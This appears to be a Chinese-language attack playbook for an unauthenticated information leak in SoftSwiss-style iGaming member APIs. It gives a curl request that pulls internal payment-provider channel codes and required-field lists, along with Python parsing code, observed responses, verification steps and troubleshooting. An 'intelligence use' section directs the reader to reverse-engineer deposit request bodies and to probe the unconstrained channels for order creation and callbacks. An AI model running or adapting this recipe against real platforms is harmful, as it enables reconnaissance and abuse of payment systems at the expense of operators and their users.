# ============================================================
# 匿名读取 Player 字段定义 + 内部 PSP 通道字典（后台支付路由配置越界下发）
# 靶标形态：SoftSwiss 系 iGaming 平台会员 API（api.<主域>，Rails 风格 JSON，响应头 x-runtime）
# 前置：零凭据（无账号 / 无 Cookie / 无 Authorization）；出站必须直连
# ============================================================

H='https://api.<主域>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# ---------- 1) 主判据：匿名一发 ----------
curl -sS --noproxy '*' -D r1.hdr -o r1.body \
  -H "User-Agent: $UA" \
  -H 'Accept: application/vnd.softswiss.v1+json' \
  "$H/api/info/player_fields?player_country=AE"
# 成立（本例）：
#   HTTP/2 200
#   content-type: application/vnd.softswiss.v1+json; charset=utf-8
#   x-runtime: 0.047577
#   access-control-allow-origin: https://www.<主域>
#   size 5833B / md5 c5f1a29a394e3e09f8e2e7044b6827f7（AE 样本；5~9KB 区间，随 state 枚举长度变）
# 注意：判 200 不够，必须解析体确认 payment_systems 非空

# ---------- 2) 解析与量化 ----------
python3 - <<'EOF'
import json, hashlib
d = json.load(open('r1.body'))
print('fields', len(d['fields']))            # 本例 22
print('contexts', {k: (len(v) if isinstance(v, list) else 'dict') for k, v in d['contexts'].items()})
ps = d['contexts']['payment_systems']
for prov, chans in ps.items():
    empt = sum(1 for c in chans.values() if not c.get('deposit') and not c.get('cashout'))
    print(prov, 'channels=', len(chans), 'both_empty=', empt)
print('canonical_sha256', hashlib.sha256(json.dumps(ps, sort_keys=True).encode()).hexdigest())
EOF
# 本例输出：fields 22；contexts = registration(11)/deposit(6)/cashout(6)/edition(14)/payment_systems(dict)
#   fppseamless 41 / cpp_exchange 1 / cpp 1 = 43 条通道；21 条两侧必填均为 []

# ---------- 3) 命中判据（逐条对照） ----------
# 3.1 出现真实 PSP 通道代号，形如 <供应商前缀>~<通道 slug>：
#     APM129~pix-qr-apm129 / CCPSP79~open-banking-ccpsp79 / CCPSP79~eps-ccpsp79 /
#     utorg~mach / interac~interac / mpay~havale / directa-24~directa24-pix / card-acquirer
# 3.2 每条通道带 deposit[] / cashout[] 必填字段数组（这就是建单契约）：
#     例 card-acquirer.deposit = address, city, country, postal_code,
#        first_name, last_name, date_of_birth, mobile_phone（8 项）
#     例 APM129~pix-qr-apm129 .deposit = first_name, last_name, mobile_phone,
#        postal_code, country, address；.cashout = first_name, last_name, mobile_phone
# 3.3 大量通道两侧必填空（本例 21/43）→ 无字段约束即可建单的通道占一半
# 3.4 同时下发 fields[] 22 项定义（email/password/nickname/country/currency/
#     first_name/last_name/date_of_birth/city/state/address/postal_code/cpf_brasil/
#     mobile_phone/captcha/bonus_code ...，逐项带 type/once_set/length/inclusion）
#     + contexts 的权威 permit 清单（registration/deposit/cashout/edition）
# ⇒ 属后台支付路由配置，不是玩家可见业务数据；匿名可达即越界

# ---------- 4) 必做的三条排除项（防止把"本来就该公开"当漏洞） ----------
# 4.1 国家裁剪排除：同轮发 player_country=AE/BR/DE/US/GB（间隔 >=8.5s），
#     比较 payment_systems 的 canonical JSON(sort_keys) sha256 —— 五国全等即全局单一配置
#     本例 sha256 = 31f41a2c85282efda74454013d58d1d97ad2fa8df6b4fb697f245556468f26b7
#     长度差异全部由 fields[state].inclusion 的行政区枚举解释（AE 7 / BR 27 / DE 16 / US 57 / GB 220）
#     抹掉 fields[state].inclusion 后整份 body 五国逐字节全等
# 4.2 登录态排除：带自建账号 _casino_session 请求同 URL，
#     响应 200/5833B/md5 与匿名逐字节全等 ⇒ 不存在"前台也必须看到所以无妨"的裁剪逻辑
# 4.3 同前缀对照：/api/info/statuses 匿名同样 200 全量下发内部标签（另条 kb#27681），
#     但与本条端点/数据不同，不构成重复

# ---------- 5) 情报用法（仅选路，不要当资金面） ----------
# - 通道代号 -> 直接定位各 PSP 的回调/建单命名空间，配合逐通道 deposit[] 逆向构造合法请求体
# - 21 条两侧必填为空的通道 = 建单无字段约束，优先作为充值建单/回调探测的候选
# - 只读端点，本身不落单、不改余额；拿到后仍需在 /api/... 建单面验证真实受理

# ---------- 失败时的常见原因 ----------
# - 406 / 0B：Accept 必须 application/vnd.softswiss.v1+json 或 */*；用 application/json 会被拒
# - 000 / TLS EOF：走了代理被改写 —— 必须 --noproxy '*'（requests 用 trust_env=False）
# - 404 / HTML：打到了主站前端域；应打 api.<主域>
# - 200 但 payment_systems 为空 / 只剩少数通道：已收口或按租户裁剪，本条不成立
# - 200 但通道代号是占位符（如 base 只有空数组）：可能是无支付配置的测试租户，换可信租户复测